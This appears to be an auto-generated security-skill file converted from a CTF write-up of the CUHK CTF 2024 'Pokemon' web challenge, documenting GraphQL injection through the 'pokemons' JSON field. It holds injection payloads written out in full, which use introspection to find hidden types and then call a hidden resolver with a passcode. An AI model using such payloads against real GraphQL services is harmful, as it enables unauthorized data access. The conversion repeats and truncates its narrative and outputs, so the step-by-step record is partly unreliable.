---
id: challenge-pokemon-2bec74
name: Pokemon
description: Solved by: @siunam 3 solves / 483 points Author: @chemistrying Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [pokemon, general, cuhk ctf 2024]
tools: [burpsuite, cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-64f125fdf8db
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Pokemon

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-64f125fdf8db.json` (`TECH-193BB34B454AC2F9`)
**Source validation:** `imported`

## When to use

- Pokemon
- general
- CUHK CTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can add and compare different Pokemon characters' stats. Let's click on the "Add new Pokemon Comparator" button! After clicking on that button, we can enter a Pokemon's name, check its stats checkboxes, and click the "Add new Pokemon" button. Let's try Pokemon "Charizard": Then, we can click the "Compare!" button: Burp Suite HTTP history: After clicking the "Compare!" button, it'll send a POST request to /api/query with the following JSON object data: And the server respo Documented artifact: { "pokemons": [ "Charizard" ], "compares": [ "id", "type1", "type2", "abilities", "hp", "attack" ] }

**Expected:** { "data": { [...] "injected_query": { "types": [ { "name": "Pokemon" }, [...] { "name":"Digimon0x0000298c" }, [...] { "name":"Query" }, [...] ] } } } ... { "data": { [...] "injected_query": { "fields": [ { "name": "hello", "type": { "kind": "SCALAR", "name": "String" } }, { "name": "bye", "type": { "kind": "SCALAR", "name": "String" } }, { "name": "pokemon", "type": { "kind": "OBJECT", "name": "Pokemon" } }, { "name": "digimOwOUwURawrn38408375018458385023841203489738570123", "type": { "kind": "O

### 2. Enumeration (command 2)

Index page: In here, we can add and compare different Pokemon characters' stats. Let's click on the "Add new Pokemon Comparator" button! After clicking on that button, we can enter a Pokemon's name, check its stats checkboxes, and click the "Add new Pokemon" button. Let's try Pokemon "Charizard": Then, we can click the "Compare!" button: Burp Suite HTTP history: After clicking the "Compare!" button, it'll send a POST request to /api/query with the following JSON object data: And the server respo Documented artifact: { "data": { "_1": { "abilities": "Blaze / Solar Power", "attack": 84, "hp": 78, "id": 6, "type1": "Fire", "type2": "Flying" } } }

**Expected:** { "data": { [...] "injected_query": { "types": [ { "name": "Pokemon" }, [...] { "name":"Digimon0x0000298c" }, [...] { "name":"Query" }, [...] ] } } } ... { "data": { [...] "injected_query": { "fields": [ { "name": "hello", "type": { "kind": "SCALAR", "name": "String" } }, { "name": "bye", "type": { "kind": "SCALAR", "name": "String" } }, { "name": "pokemon", "type": { "kind": "OBJECT", "name": "Pokemon" } }, { "name": "digimOwOUwURawrn38408375018458385023841203489738570123", "type": { "kind": "O

### 3. Enumeration (command 3)

Index page: In here, we can add and compare different Pokemon characters' stats. Let's click on the "Add new Pokemon Comparator" button! After clicking on that button, we can enter a Pokemon's name, check its stats checkboxes, and click the "Add new Pokemon" button. Let's try Pokemon "Charizard": Then, we can click the "Compare!" button: Burp Suite HTTP history: After clicking the "Compare!" button, it'll send a POST request to /api/query with the following JSON object data: And the server respo Documented artifact: { _1: pokemon(name:"Charizard"") { id type1 type2 abilities hp attack } }

**Expected:** { "data": { [...] "injected_query": { "types": [ { "name": "Pokemon" }, [...] { "name":"Digimon0x0000298c" }, [...] { "name":"Query" }, [...] ] } } } ... { "data": { [...] "injected_query": { "fields": [ { "name": "hello", "type": { "kind": "SCALAR", "name": "String" } }, { "name": "bye", "type": { "kind": "SCALAR", "name": "String" } }, { "name": "pokemon", "type": { "kind": "OBJECT", "name": "Pokemon" } }, { "name": "digimOwOUwURawrn38408375018458385023841203489738570123", "type": { "kind": "O

### 4. Exploitation

Armed with the above information, we can try to query digimOwOUwURawrn38408375018458385023841203489738570123 with argument passcode and name. But before we do that, we need to know the return object type Digimon0x000141a0's fields. Query object type Digimon0x000141a0's fields: Response: Oh! Object type Digimon0x000141a0 has field flag! Now we can finally query digimOwOUwURawrn38408375018458385023841203489738570123! Response: Huh? The flag is not here? If you remember, object type Digimon0x000141 Documented artifact: { "pokemons": [ "anything\"){id},injected_query:__type(name:\"Digimon0x000141a0\"){name,<REDACTED_FLAG>}}#" ], "compares": [] }

**Expected:** { "data": { [...] "injected_query": { "fields": [ { "name": "id" }, { "name": "name" }, { "name": "level" }, { "name": "type" }, { "name": "attribute" }, { "name": "description" }, { "name": "flag" }, { "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b" }, { "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5" }, { "name": "tokenb20e3fc8e392aeae90db75a40648ad4aa87d13830ef9eb80343b960130ec2d3e" } ], "name": "Digimon0x000141a0" } } } ... { "d

### 5. Exploitation (command 2)

Armed with the above information, we can try to query digimOwOUwURawrn38408375018458385023841203489738570123 with argument passcode and name. But before we do that, we need to know the return object type Digimon0x000141a0's fields. Query object type Digimon0x000141a0's fields: Response: Oh! Object type Digimon0x000141a0 has field flag! Now we can finally query digimOwOUwURawrn38408375018458385023841203489738570123! Response: Huh? The flag is not here? If you remember, object type Digimon0x000141 Documented artifact: { "pokemons": [ "anything\"){id},injected_query:digimOwOUwURawrn38408375018458385023841203489738570123(passcode:\"dish-percent-drop-brief\",name:\"Flagmon\"){flag}}#" ], "compares": [] }

**Expected:** { "data": { [...] "injected_query": { "fields": [ { "name": "id" }, { "name": "name" }, { "name": "level" }, { "name": "type" }, { "name": "attribute" }, { "name": "description" }, { "name": "flag" }, { "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b" }, { "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5" }, { "name": "tokenb20e3fc8e392aeae90db75a40648ad4aa87d13830ef9eb80343b960130ec2d3e" } ], "name": "Digimon0x000141a0" } } } ... { "d

### 6. Exploitation (command 3)

Armed with the above information, we can try to query digimOwOUwURawrn38408375018458385023841203489738570123 with argument passcode and name. But before we do that, we need to know the return object type Digimon0x000141a0's fields. Query object type Digimon0x000141a0's fields: Response: Oh! Object type Digimon0x000141a0 has field flag! Now we can finally query digimOwOUwURawrn38408375018458385023841203489738570123! Response: Huh? The flag is not here? If you remember, object type Digimon0x000141 Documented artifact: { "pokemons": [ "anything\"){id},injected_query:digimOwOUwURawrn38408375018458385023841203489738570123(passcode:\"dish-percent-drop-brief\",name:\"Flagmon\"){tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b}}#" ], "compares": [] }

**Expected:** { "data": { [...] "injected_query": { "fields": [ { "name": "id" }, { "name": "name" }, { "name": "level" }, { "name": "type" }, { "name": "attribute" }, { "name": "description" }, { "name": "flag" }, { "name": "tokenf0e4c2f76c58916ec258f246851bea091d14d4247a2fc3e18694461b1816e13b" }, { "name": "tokend743cb4b22397cf64e0117fd83d29ca1e059c698b8155a3771417e24458e2bb5" }, { "name": "tokenb20e3fc8e392aeae90db75a40648ad4aa87d13830ef9eb80343b960130ec2d3e" } ], "name": "Digimon0x000141a0" } } } ... { "d

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
